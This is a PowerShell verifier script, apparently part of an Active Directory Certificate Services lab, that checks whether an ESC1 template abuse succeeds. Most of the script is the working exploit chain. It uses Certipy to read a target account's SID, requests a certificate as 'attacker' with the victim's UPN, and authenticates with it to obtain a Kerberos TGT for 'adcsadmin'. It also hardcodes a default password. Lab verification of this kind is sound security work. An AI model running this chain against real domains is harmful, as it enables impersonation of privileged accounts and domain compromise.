# ESC1 verifier for a Windows host.
# Exit 0: TGT for adcsadmin. Exit 1: exploit failed. Exit 2: lab unhealthy.
[CmdletBinding()]
param()

$ErrorActionPreference = 'Continue'

$domain = if ($env:LAB_DOMAIN) { $env:LAB_DOMAIN } else { 'corp.test' }
$dcIp   = if ($env:LAB_DC_IP)  { $env:LAB_DC_IP }  else { '10.213.1.10' }
$caIp   = if ($env:LAB_CA_IP)  { $env:LAB_CA_IP }  else { '10.213.1.11' }
$pass   = if ($env:LAB_PASSWORD) { $env:LAB_PASSWORD } else { 'Passw0rd!' }
$template = if ($env:LAB_TEMPLATE) { $env:LAB_TEMPLATE } else { 'User' }
$caName = if ($env:LAB_CA_NAME) { $env:LAB_CA_NAME } else { 'CORP-CA' }

function Fail-Unhealthy([string] $Message) {
    Write-Host "[verify] unhealthy: $Message" -ForegroundColor Red
    exit 2
}

function Fail-Exploit([string] $Message) {
    Write-Host "[verify] exploit failed: $Message" -ForegroundColor Red
    exit 1
}

$certipy = Join-Path $env:USERPROFILE '.local\share\adcs-lab\venv\Scripts\certipy.exe'
if (-not (Test-Path $certipy)) {
    $cmd = Get-Command certipy -ErrorAction SilentlyContinue
    if ($cmd) { $certipy = $cmd.Source }
}
if (-not $certipy) { Fail-Unhealthy 'certipy is not on PATH' }

if (-not (Test-NetConnection -ComputerName $dcIp -Port 389 -InformationLevel Quiet -WarningAction SilentlyContinue)) {
    Fail-Unhealthy "cannot reach ${dcIp}:389"
}

$work = Join-Path $env:TEMP ("adcs-esc01-" + [guid]::NewGuid().ToString('N'))
New-Item -ItemType Directory -Path $work -Force | Out-Null
Push-Location $work
try {
    $read = & $certipy account -u "adcsadmin@$domain" -p $pass -dc-ip $dcIp -ldap-scheme ldap -user adcsadmin read 2>&1 | Out-String
    $sid = [regex]::Match($read, 'S-1-5-21-[0-9-]+').Value
    if (-not $sid) { Fail-Unhealthy 'could not read adcsadmin SID' }
    Write-Host "[verify] adcsadmin SID: $sid"

    & $certipy req -u "attacker@$domain" -p $pass -dc-ip $dcIp `
        -target $caIp -ca $caName -template $template `
        -upn "adcsadmin@$domain" -sid $sid
    if ($LASTEXITCODE -ne 0) { Fail-Exploit 'certificate request denied' }
    if (-not (Test-Path 'adcsadmin.pfx')) { Fail-Exploit 'certipy did not produce adcsadmin.pfx' }

    & $certipy auth -pfx adcsadmin.pfx -dc-ip $dcIp
    $authExit = $LASTEXITCODE
    if (-not (Test-Path 'adcsadmin.ccache')) { Fail-Exploit 'no Kerberos credential cache produced' }
    if ($authExit -ne 0) {
        Write-Warning 'TGT obtained, but Certipy NT hash retrieval failed; the verifier accepts the TGT.'
    }

    Write-Host '[verify] success: TGT for adcsadmin obtained'
    exit 0
}
finally {
    Pop-Location
    Remove-Item -LiteralPath $work -Recurse -Force -ErrorAction SilentlyContinue
}
